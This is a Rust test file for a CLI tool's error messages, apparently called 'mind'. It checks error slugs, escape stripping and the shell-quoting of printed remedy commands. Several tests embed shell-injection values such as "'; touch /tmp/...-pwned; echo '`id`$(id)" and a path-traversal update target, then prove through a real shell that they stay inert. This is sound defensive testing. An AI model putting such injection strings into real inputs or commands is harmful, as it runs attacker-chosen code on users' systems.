        "self-update-policy"
    );
    // spec: CLI-243
    assert_eq!(
        MindError::HomebrewManaged { path: "p".into() }.kind(),
        "homebrew-managed"
    );
    assert_eq!(MindError::HomeDirNotFound.kind(), "home-dir-not-found");
    assert_eq!(MindError::NestedInHook.kind(), "nested-in-hook");
    let holder = String::new();
    assert_eq!(MindError::LockBusy { holder }.kind(), "lock-busy");
    assert_eq!(MindError::GitNotFound.kind(), "git-not-found");
    assert_eq!(MindError::ReleaseAssetEmpty.kind(), "release-asset-empty");
    assert_eq!(MindError::LobeTargetRequired.kind(), "lobe-target-required");
    // spec: STO-87
    assert_eq!(
        MindError::ManifestJournal {
            path: "j".into(),
            reason: "r".into()
        }
        .kind(),
        "manifest-journal"
    );
    assert_eq!(
        MindError::RecoveryPending { path: "j".into() }.kind(),
        "recovery-pending"
    );
    // spec: LIFE-61
    assert_eq!(
        MindError::TransactionJournal {
            path: "j".into(),
            reason: "r".into()
        }
        .kind(),
        "transaction-journal"
    );
    // spec: HOOK-103 CLI-195 -- the two `hooks run` error variants carry
    // stable slugs.
    assert_eq!(
        MindError::BuildEventRequiresItemTarget.kind(),
        "build-event-requires-item-target"
    );
    assert_eq!(
        MindError::ItemsEventRequiresSourceTarget.kind(),
        "items-event-requires-source-target"
    );
    assert_eq!(
        MindError::HookAborted { label: "h".into() }.kind(),
        "hook-aborted"
    );
    // spec: POL-78 POL-79
    assert_eq!(
        MindError::HooksForbidden {
            identity: "i".into()
        }
        .kind(),
        "hooks-forbidden"
    );
    assert_eq!(
        MindError::AcceptHooksForbidden.kind(),
        "accept-hooks-forbidden"
    );
    // spec: HOOK-171 CLI-254
    assert_eq!(
        MindError::HookInterrupted {
            event: "install",
            label: "setup".into(),
            owner: "source 's'".into(),
        }
        .kind(),
        "hook-interrupted"
    );
    assert_eq!(
        MindError::BadHistorySince { value: "x".into() }.kind(),
        "bad-history-since"
    );
    // spec: LNK-14 -- the malformed-item-link error carries a stable slug.
    assert_eq!(
        MindError::BadItemLink {
            url: "u".into(),
            reason: "r".into()
        }
        .kind(),
        "bad-item-link"
    );
    // spec: CLI-212 CLI-213 -- a gone linked source's clone carries its own
    // stable slug, distinct from the generic scan failures.
    assert_eq!(
        MindError::LinkedSourceGone {
            source_name: "s".into(),
            path: "p".into(),
        }
        .kind(),
        "linked-source-gone"
    );
    // spec: HOOK-107 -- "ran nothing because consent was unavailable"
    // carries its own stable slug, distinct from HookAborted.
    assert_eq!(
        MindError::HooksNotRun {
            target: "t".into(),
            event: "install".into(),
            skipped: 1,
            resolved: vec!["t".into()],
        }
        .kind(),
        "hooks-not-run"
    );
    // spec: PROF-8 -- the install-profile error variants carry stable slugs.
    assert_eq!(
        MindError::InvalidProfileName {
            name: "Bad".into(),
            reason: "r".into(),
        }
        .kind(),
        "invalid-profile-name"
    );
    assert_eq!(
        MindError::ProfileNotFound {
            profile: "p".into(),
            source_name: "s".into(),
            declared: vec![],
        }
        .kind(),
        "profile-not-found"
    );
    assert_eq!(
        MindError::ProfileFlagOnItemLink {
            flag: "--profile".into()
        }
        .kind(),
        "profile-flag-on-item-link"
    );

    // Every slug must be non-empty and kebab-case (lowercase, hyphens only).
    let samples: &[(&str, &MindError)] = &[
        (
            "item-not-found",
            &MindError::ItemNotFound {
                query: "x".into(),
                sources: 0,
            },
        ),
        ("home-dir-not-found", &MindError::HomeDirNotFound),
        ("git-not-found", &MindError::GitNotFound),
    ];
    for (expected, err) in samples {
        let slug = err.kind();
        assert_eq!(slug, *expected, "slug mismatch for variant");
        assert!(
            !slug.is_empty(),
            "slug must be non-empty for variant {expected}"
        );
        assert!(
            slug.chars().all(|c| c.is_ascii_lowercase() || c == '-'),
            "slug must be lowercase kebab-case: {slug}"
        );
    }
}

// ProfileNotFound lists the declared profiles, or says there are none, and
// strips terminal escapes from the source-controlled source name.
#[test]
fn profile_not_found_lists_declared_or_says_none() {
    let listed = MindError::ProfileNotFound {
        profile: "full".into(),
        source_name: "o/r".into(),
        declared: vec!["basic".into(), "default".into()],
    }
    .to_string();
    assert!(listed.contains("'full'"), "{listed}");
    assert!(listed.contains("basic, default"), "{listed}");
    let none = MindError::ProfileNotFound {
        profile: "full".into(),
        source_name: "o/\u{1b}[31mr".into(),
        declared: vec![],
    }
    .to_string();
    assert!(none.contains("declares no profiles"), "{none}");
    assert!(
        !none.contains('\u{1b}'),
        "source name must be sanitized: {none}"
    );
}

// spec: PROF-8
#[test]
fn profile_flag_on_item_link_names_the_flag() {
    let msg = MindError::ProfileFlagOnItemLink {
        flag: "--all-profiles".into(),
    }
    .to_string();
    assert!(
        msg.starts_with("--all-profiles cannot be used with an item link"),
        "{msg}"
    );
}

// spec: PROF-14
#[test]
fn profile_errors_strip_escapes_from_every_echoed_field() {
    let e = MindError::InvalidProfileName {
        name: "\u{1b}[31mBad".into(),
        reason: "it is bad".into(),
    }
    .to_string();
    assert!(!e.contains('\u{1b}'), "{e:?}");
    assert!(e.contains("Bad") && e.contains("it is bad"), "{e}");

    let e = MindError::ProfileNotFound {
        profile: "\u{1b}[31mnope".into(),
        source_name: "\u{1b}[2Jo/r".into(),
        declared: vec!["a\u{1b}[0m".into(), "b".into()],
    }
    .to_string();
    assert!(!e.contains('\u{1b}'), "{e:?}");
    assert!(
        e.contains("declared profiles: a, b"),
        "declared list, in order: {e}"
    );
    assert!(e.contains("'nope'") && e.contains("'o/r'"), "{e}");

    // The no-declared branch sanitizes the queried profile as well.
    let e = MindError::ProfileNotFound {
        profile: "\u{1b}[31mnope".into(),
        source_name: "o/r".into(),
        declared: vec![],
    }
    .to_string();
    assert!(!e.contains('\u{1b}'), "{e:?}");
    assert!(e.contains("declares no profiles"), "{e}");
    assert!(!e.contains("declared profiles:"), "{e}");
}

// spec: CLI-212 CLI-213
#[test]
fn linked_source_gone_names_source_and_remedy() {
    // The message must name the source, the vanished path, and the exact
    // `unmeld` remedy so it is directly actionable.
    let e = MindError::LinkedSourceGone {
        source_name: "local/tmp/starter".into(),
        path: "/tmp/starter".into(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("local/tmp/starter"),
        "must name the source: {msg}"
    );
    assert!(msg.contains("/tmp/starter"), "must name the path: {msg}");
    assert!(
        msg.contains("mind unmeld 'local/tmp/starter'"),
        "must give the copy-pasteable, shell-quoted unmeld remedy (CLI-225): {msg}"
    );
}

// spec: HOOK-107 HOOK-106
#[test]
fn hooks_not_run_names_target_count_and_remedy() {
    let e = MindError::HooksNotRun {
        target: "myrepo".into(),
        event: "install".into(),
        skipped: 2,
        resolved: vec!["myrepo".into()],
    };
    let msg = e.to_string();
    assert!(msg.contains("myrepo"), "must name the target: {msg}");
    assert!(msg.contains('2'), "must name the skipped count: {msg}");
    // spec: HOOK-106 -- every resolved identity is shell-quoted (single
    // quotes) before it lands in the printed command, even one with no
    // metacharacters, since quoting is applied unconditionally rather than
    // only when something "looks dangerous" (`shell_quote`).
    assert!(
        msg.contains("mind hooks run 'myrepo' --event install --accept-hooks=install"),
        "must give the copy-pasteable, shell-quoted remedy: {msg}"
    );
}

/// HOOK-106: the remedy re-selects the event the run selected. Without the
/// `--event` segment the printed command re-runs the source's INSTALL
/// hooks, which is different code than the uninstall hooks that were
/// skipped -- a silent substitution for anyone who copy-pastes it.
// spec: HOOK-106
#[test]
fn hooks_not_run_remedy_carries_the_selected_event() {
    let e = MindError::HooksNotRun {
        target: "myrepo".into(),
        event: "uninstall".into(),
        skipped: 1,
        resolved: vec!["myrepo".into()],
    };
    let msg = e.to_string();
    assert!(
        msg.contains("mind hooks run 'myrepo' --event uninstall --accept-hooks=uninstall"),
        "the remedy must re-select the uninstall event: {msg}"
    );
    assert!(
        !msg.contains("--event install"),
        "the remedy must not name a different event than the run selected: {msg}"
    );
}

/// When several sources/items resolved and contributed a skipped hook (a
/// glob selector), the message must not synthesize a single "re-run with
/// 'mind hooks run <target> ...'" command from the raw (possibly glob)
/// selector: that string, pasted into a shell, could glob-expand against
/// the caller's cwd instead of naming a real source. Instead every
/// resolved identity is listed so the reader substitutes one at a time.
// spec: HOOK-106 HOOK-107
#[test]
fn hooks_not_run_several_resolved_targets_lists_names_not_one_fake_command() {
    let e = MindError::HooksNotRun {
        target: "*".into(),
        event: "install".into(),
        skipped: 3,
        resolved: vec!["github.com/a/one".into(), "github.com/a/two".into()],
    };
    let msg = e.to_string();
    assert!(msg.contains('3'), "must name the skipped count: {msg}");
    assert!(
        msg.contains("github.com/a/one") && msg.contains("github.com/a/two"),
        "must list every resolved identity: {msg}"
    );
    assert!(
        !msg.contains("mind hooks run * --event"),
        "must never echo the raw glob selector back into a runnable-looking \
             remedy command: {msg}"
    );
    assert!(
        !msg.contains(
            "mind hooks run github.com/a/one --event install \
             --accept-hooks=install"
        ) && !msg.contains(
            "mind hooks run github.com/a/two --event install \
                     --accept-hooks=install"
        ),
        "must not synthesize a single command for either resolved name either \
             (both had work, so neither alone is the whole remedy): {msg}"
    );
}

// spec: CLI-215
#[test]
fn invalid_repo_spec_names_local_path_forms() {
    // mind review --help documents local-path forms as an accepted target;
    // the error naming the accepted spec shapes must not omit them.
    let e = MindError::InvalidRepoSpec {
        spec: "bogus".into(),
    };
    let msg = e.to_string();
    assert!(msg.contains("./rel/path"), "must mention './': {msg}");
    assert!(msg.contains("../rel/path"), "must mention '../': {msg}");
    assert!(
        msg.contains("/abs/path"),
        "must mention an absolute path: {msg}"
    );
    assert!(msg.contains("file://"), "must mention 'file://': {msg}");
}

// spec: STO-56
#[test]
fn lobe_base_missing_displays_path() {
    // LobeBaseMissing must name the missing path in its message and carry the
    // correct kind slug ("lobe-base-missing").
    let path = std::path::PathBuf::from("/nonexistent/myproject");
    let e = MindError::LobeBaseMissing { path: path.clone() };
    let msg = e.to_string();
    assert!(
        msg.contains("/nonexistent/myproject"),
        "must include the path: {msg}"
    );
    assert!(
        msg.contains("does not exist"),
        "must say directory does not exist: {msg}"
    );
    assert_eq!(e.kind(), "lobe-base-missing", "kind slug must be stable");
}

// spec: STO-69
#[test]
fn unsafe_clone_path_names_path_and_identity() {
    // The message must name both the offending resolved path and the
    // source identity it belongs to, and carry the stable
    // "unsafe-clone-path" kind slug.
    let e = MindError::UnsafeClonePath {
        path: PathBuf::from("/home/user/evil"),
        identity: "../../victim".into(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("/home/user/evil"),
        "must include the offending path: {msg}"
    );
    assert!(
        msg.contains("../../victim"),
        "must include the source identity: {msg}"
    );
    assert!(
        msg.contains("sources tree"),
        "must say it resolves outside the sources tree: {msg}"
    );
    assert_eq!(e.kind(), "unsafe-clone-path", "kind slug must be stable");
}

// spec: HOOK-105 HOOK-106
#[test]
fn ambiguous_hook_target_names_both_disambiguated_forms() {
    // The message must name the ambiguous target string once as the source
    // form (prefixed with `source:`) and once as a kind-qualified item ref,
    // so a reader can copy either escape directly.
    let e = MindError::AmbiguousHookTarget {
        target: "local/base/repo#dev".into(),
        item_forms: vec!["local/base/repo#skill:dev".into()],
    };
    let msg = e.to_string();
    assert!(
        msg.contains("local/base/repo#dev"),
        "must name the ambiguous target: {msg}"
    );
    assert!(
        msg.contains("source:local/base/repo#dev"),
        "must name the source-targeting escape: {msg}"
    );
    assert!(
        msg.contains("local/base/repo#skill:dev"),
        "must name the kind-qualified item escape: {msg}"
    );
    assert_eq!(
        e.kind(),
        "ambiguous-hook-target",
        "kind slug must be stable"
    );
}

/// HOOK-105/HOOK-106 (P0 injection, the fix this shard exists for):
/// `AmbiguousHookTarget`'s two runnable-command examples must shell-quote
/// `target` and the item form, exactly as `HooksNotRun`'s remedy does.
/// Before this fix both were interpolated bare inside a hand-written
/// `'source:{target}'` / `'{}'` frame; an identity carrying an embedded
/// single quote breaks out of that bare frame, and `;`/`$(...)`/backtick
/// ride along unquoted once it has. Proved two ways: the printed message
/// must carry the properly `shell_quote`d form (not the broken bare
/// interpolation), and running each disambiguating command through a real
/// shell must leave the identity intact as one literal argument with the
/// injected `touch` never firing.
// spec: HOOK-105 HOOK-106
#[test]
fn ambiguous_hook_target_shell_quotes_both_runnable_examples() {
    use std::process::Command;

    let target = "x'; touch /tmp/mind-hook-105-pwned; echo '`id`$(id)".to_string();
    let item_form =
        "local/base/x'; touch /tmp/mind-hook-105-item-pwned; echo '#skill:x".to_string();
    let e = MindError::AmbiguousHookTarget {
        target: target.clone(),
        item_forms: vec![item_form.clone()],
    };
    let msg = e.to_string();

    // The source-targeting example must carry the shell-quoted
    // `source:<target>` argument, not a bare interpolation.
    let quoted_source = shell_quote(&format!("source:{target}"));
    assert!(
        msg.contains(&format!("mind hooks run {quoted_source}")),
        "the source-targeting example must be shell-quoted: {msg}"
    );
    assert!(
        !msg.contains(&format!("mind hooks run 'source:{target}'")),
        "must never fall back to the broken bare `'source:{{target}}'` \
             interpolation: {msg}"
    );

    // The item-targeting example must carry the shell-quoted item form.
    let quoted_item = shell_quote(&item_form);
    assert!(
        msg.contains(&format!("mind hooks run {quoted_item}")),
        "the item-targeting example must be shell-quoted: {msg}"
    );
    assert!(
        !msg.contains(&format!("mind hooks run '{item_form}'")),
        "must never fall back to the broken bare `'{{item_form}}'` \
             interpolation: {msg}"
    );

    // Execution proof, mirroring `shell_quote_round_trips_a_malicious_identity_through_a_real_shell`:
    // extract each `mind hooks run <arg>` example and run it through a
    // real shell with `mind` swapped for `printf`, so an injection would
    // fire the embedded `touch` rather than the argument being handed to
    // `printf` as inert data.
    if Command::new("sh").arg("-c").arg("true").status().is_err() {
        return;
    }
    for (sentinel_path, command) in [
        (
            "/tmp/mind-hook-105-pwned",
            format!("mind hooks run {quoted_source}"),
        ),
        (
            "/tmp/mind-hook-105-item-pwned",
            format!("mind hooks run {quoted_item}"),
        ),
    ] {
        let sentinel = std::path::Path::new(sentinel_path);
        let _ = std::fs::remove_file(sentinel);
        let probe = command.replacen("mind hooks run", "printf '%s\\n'", 1);
        let out = Command::new("sh")
            .arg("-c")
            .arg(&probe)
            .output()
            .expect("sh -c must run");
        assert!(
            out.status.success(),
            "the quoted example must parse as one shell argument: {probe:?}\nstderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            !sentinel.exists(),
            "the injected 'touch' must not have executed via the printed \
                 example: {probe:?}"
        );
        let _ = std::fs::remove_file(sentinel);
    }
}

/// HOOK-106 Fix 2: the SAME whole-frame-paste proof as
/// `commands::hooks_run::tests::source_skip_note_whole_framed_remedy_is_inert_when_pasted_with_the_frame`,
/// for `HooksNotRun`'s single-match arm. On the OLD double-quote
/// presentation frame, copying the frame's own `"` characters together
/// with the (already single-quoted) identity re-exposed `$`/backtick
/// inside it; the new frame carries no shell-quote character, so pasting
/// it whole must stay inert.
// spec: HOOK-106
#[test]
fn hooks_not_run_message_whole_framed_remedy_is_inert_when_pasted_with_the_frame() {
    use std::process::Command;
    if Command::new("sh").arg("-c").arg("true").status().is_err() {
        return;
    }
    let sentinel = std::path::Path::new("/tmp/mind-hook-106-whole-frame-pwned");
    let _ = std::fs::remove_file(sentinel);
    let evil =
        "$(touch /tmp/mind-hook-106-whole-frame-pwned)`touch /tmp/mind-hook-106-whole-frame-pwned`"
            .to_string();
    let msg = hooks_not_run_message("target", "install", 1, std::slice::from_ref(&evil));

    let lead_at = msg
        .find("re-run unattended with:")
        .expect("message has a remedy frame");
    let framed_remedy = &msg[lead_at..];

    // `mind` is stubbed: the paste must not run an installed one on the real
    // home.
    let pasted = format!("mind() {{ :; }}\n{framed_remedy}");
    let _ = Command::new("sh").arg("-c").arg(pasted).output();
    assert!(
        !sentinel.exists(),
        "pasting the whole framed remedy (frame included) must not execute \
             the embedded command substitution: {framed_remedy:?}"
    );
    let _ = std::fs::remove_file(sentinel);
}

#[test]
fn self_update_policy_displays_detail() {
    // spec: POL-52 -- the disabled case reads "self-update is disabled by the
    // managed policy" (carried as `detail`).
    let disabled = MindError::SelfUpdatePolicy {
        detail: "self-update is disabled by the managed policy".into(),
    }
    .to_string();
    assert!(
        disabled.contains("disabled by the managed policy"),
        "disabled detail must appear: {disabled}"
    );

    // spec: POL-53 -- the pin-mismatch case names the pin and the conflict.
    // This pins the message shape the `src/commands/evolve.rs` pin-conflict
    // path produces.
    let mismatch = MindError::SelfUpdatePolicy {
        detail: "managed policy pins self-update to 0.14.0; --to 0.15.0 conflicts with the pin"
            .into(),
    }
    .to_string();
    assert!(mismatch.contains("0.14.0"), "must name the pin: {mismatch}");
    assert!(
        mismatch.contains("0.15.0"),
        "must name the requested version: {mismatch}"
    );
    assert!(
        mismatch.contains("conflicts"),
        "must say 'conflicts': {mismatch}"
    );
}

/// M21 / STO-77: a malformed `--to` target must surface as
/// `SelfUpdateInvalidTarget`, NOT `SelfUpdatePolicy` -- a distinct `kind`
/// so a reader (human or a CI log parser) does not read a bad argument as
/// a managed-policy refusal. Checks the message names the value and the
/// reason, and that the two variants' `kind()` slugs are both stable AND
/// different from each other.
#[test]
fn self_update_invalid_target_is_a_distinct_kind_from_self_update_policy() {
    // spec: STO-77
    let e = MindError::SelfUpdateInvalidTarget {
        value: "1/../../../../attacker/mind/releases/download/v1".to_string(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("attacker"),
        "message must name the rejected value: {msg}"
    );
    assert!(
        msg.contains("not a plausible"),
        "message must explain the value is implausible: {msg}"
    );
    assert_eq!(
        e.kind(),
        "self-update-invalid-target",
        "kind must be its own stable slug"
    );
    assert_ne!(
        e.kind(),
        MindError::SelfUpdatePolicy { detail: "d".into() }.kind(),
        "a malformed target must NOT share SelfUpdatePolicy's kind -- otherwise a bad \
             --to argument reads as a managed-policy refusal"
    );
}

// ---- CLI-225: printed remedies shell-quote interpolated identities -----

/// Prove a printed remedy is inert when pasted into a real shell: swap the
/// `<verb_prefix>` binary invocation for `printf '%s\n'` so an injected
/// `;`/`$(...)`/backtick would fire its embedded `touch` (dropping
/// `sentinel`) instead of being handed to the command as inert data, exactly
/// the printf-swap technique `tests/cli/hooks_run/` uses. `expected_arg` must
/// come back in printf's output as one literal argument, proving the
/// `shell_quote` passed it through unexecuted. Skips (does not fail) when no
/// `sh` is on PATH, mirroring `commands/evolve.rs`'s `have("sh")` guard.
fn assert_command_inert(command: &str, verb_prefix: &str, sentinel: &str, expected_arg: &str) {
    assert!(
        command.starts_with(verb_prefix),
        "extracted command must start with the verb: {command:?}"
    );
    if Command::new("sh").arg("-c").arg("true").status().is_err() {
        return;
    }
    let sentinel_path = std::path::Path::new(sentinel);
    let _ = std::fs::remove_file(sentinel_path);
    let probe = command.replacen(verb_prefix, "printf '%s\\n'", 1);
    let out = Command::new("sh")
        .arg("-c")
        .arg(&probe)
        .output()
        .expect("sh -c must run");
    assert!(
        !sentinel_path.exists(),
        "the injected command fired via the printed remedy: {probe:?}"
    );
    let _ = std::fs::remove_file(sentinel_path);
    assert!(
        out.status.success(),
        "the quoted remedy must parse as shell arguments: {probe:?}\nstderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        String::from_utf8_lossy(&out.stdout).contains(expected_arg),
        "the identity must survive as one literal argument: stdout {:?}",
        String::from_utf8_lossy(&out.stdout)
    );
}

/// CLI-225 (P1 injection sweep): `LinkedSourceGone`'s `mind unmeld <source>`
/// remedy must shell-quote the source identity, closing the same class the
/// `hooks run` family closed. The old message framed the raw name in single
/// quotes (`'mind unmeld {source_name}'`), so a source name carrying a `'`
/// broke out and a paste of `mind unmeld ...` ran the injected code. Proved
/// two ways: the message carries the properly `shell_quote`d form (not the
/// broken bare frame), and running the printed command through a real shell
/// leaves the identity intact with the injected `touch` never firing.
// spec: CLI-225
#[test]
fn linked_source_gone_remedy_shell_quotes_the_source_identity() {
    let evil = "s'; touch /tmp/mind-lsg-pwned; echo '`id`$(id)";
    let e = MindError::LinkedSourceGone {
        source_name: evil.to_string(),
        path: "/gone".into(),
    };
    let msg = e.to_string();
    // The runnable command the message prints, reconstructed from the same
    // `shell_quote` the Display uses. The `contains` check ties this exact
    // string to what was printed; building it directly (rather than parsing
    // it back out of prose) sidesteps the backtick in the payload, which
    // would otherwise confuse a naive backtick-delimited extraction.
    let command = format!("mind unmeld {}", shell_quote(evil));
    assert!(
        msg.contains(&command),
        "the unmeld remedy must carry the shell-quoted identity: {msg}"
    );
    assert!(
        !msg.contains(&format!("mind unmeld '{evil}'")),
        "must never fall back to the broken single-quote-framed raw name: {msg}"
    );
    assert_command_inert(&command, "mind unmeld", "/tmp/mind-lsg-pwned", evil);
}

/// CLI-225 (P1 injection sweep): `AgentCollision`'s `mind forget agent:<name>`
/// remedy must shell-quote the `agent:<name>` argument. The name is
/// source-controlled and unrestricted against shell metacharacters.
// spec: CLI-225
#[test]
fn agent_collision_remedy_shell_quotes_the_forget_argument() {
    let evil = "dev'; touch /tmp/mind-agentcol-pwned; echo '`id`";
    let e = MindError::AgentCollision(Box::new(LinkConflict {
        item: "agent:dev".into(),
        source: "github.com/a/two".into(),
        link: "agents/dev.md".into(),
        holder: format!("agent:{evil}"),
        holder_source: "github.com/a/one".into(),
        installed: true,
    }));
    let msg = e.to_string();
    let command = format!("mind forget {}", shell_quote(&format!("agent:{evil}")));
    assert!(
        msg.contains(&command),
        "the forget remedy must carry the shell-quoted agent ref: {msg}"
    );
    assert!(
        !msg.contains(&format!("mind forget agent:{evil}")),
        "must never splice the raw agent name into the runnable command: {msg}"
    );
    assert_command_inert(
        &command,
        "mind forget",
        "/tmp/mind-agentcol-pwned",
        &format!("agent:{evil}"),
    );
}

/// CLI-225 (P1 injection sweep): `SkillCollision`'s
/// `mind meld --namespace <prefix> <repo>` remedy must shell-quote the
/// suggested prefix. For a local-path meld the prefix is a directory
/// basename, which can carry `;`/`'`/whitespace; the old message interpolated
/// it bare. The `<repo>` placeholder (which carries `<`/`>` the shell would
/// read as redirections) is stripped before the round-trip so only the
/// `--namespace <prefix>` segment under test is executed.
// spec: CLI-225
#[test]
fn skill_collision_remedy_shell_quotes_the_suggested_prefix() {
    let evil = "fork'; touch /tmp/mind-skillcol-pwned; echo '`id`";
    let e = MindError::SkillCollision {
        conflicts: vec![(
            "skill".into(),
            "review".into(),
            "github.com/acme/agents".into(),
        )],
        suggested: evil.to_string(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains(&format!(
            "mind meld --namespace {} <repo>",
            shell_quote(evil)
        )),
        "the meld remedy must carry the shell-quoted prefix: {msg}"
    );
    assert!(
        !msg.contains(&format!("--namespace {evil}")),
        "must never interpolate the raw prefix into the runnable command: {msg}"
    );
    // The printed command carries a `<repo>` placeholder whose `<`/`>` the
    // shell would read as redirections, so drop it and exercise only the
    // `--namespace <prefix>` segment under test through the round-trip.
    let command = format!("mind meld --namespace {}", shell_quote(evil));
    assert_command_inert(&command, "mind meld", "/tmp/mind-skillcol-pwned", evil);
}

/// CLI-225 / M5 (P1 injection sweep): `UpgradeRenameCollision`'s
/// `mind forget <key>` remedy must shell-quote `key`. `key` is a manifest
/// key (`kind:name`) built from a source-controlled item name --
/// `catalog::is_safe_item_name` rejects only `/`, `\`, NUL, and blocked
/// Unicode, never shell metacharacters -- and the old message spliced it
/// straight into the backticked `mind forget {key}` command, so a skill
/// named e.g. `x; touch /tmp/pwned` produced a remedy that ran the
/// attacker's command when pasted. Proved two ways, mirroring the sibling
/// sweep tests above: the message carries the properly `shell_quote`d
/// form (not the broken bare splice), and running the printed command
/// through a real shell leaves the key intact with the injected `touch`
/// never firing.
// spec: CLI-225
#[test]
fn upgrade_rename_collision_remedy_shell_quotes_the_forget_argument() {
    let evil = "skill:x; touch /tmp/mind-renamecol-pwned; echo '`id`$(id)";
    let e = MindError::UpgradeRenameCollision {
        key: "skill:x".into(),
        existing: evil.to_string(),
        existing_source: "github.com/acme/one".into(),
        incoming: "skill:jx:x".into(),
        incoming_source: "github.com/acme/two".into(),
    };
    let msg = e.to_string();
    let command = format!("mind forget {}", shell_quote(evil));
    assert!(
        msg.contains(&command),
        "the forget remedy must carry the shell-quoted key: {msg}"
    );
    assert!(
        !msg.contains(&format!("mind forget {evil}")),
        "must never splice the raw key into the runnable command: {msg}"
    );
    assert_command_inert(&command, "mind forget", "/tmp/mind-renamecol-pwned", evil);
}
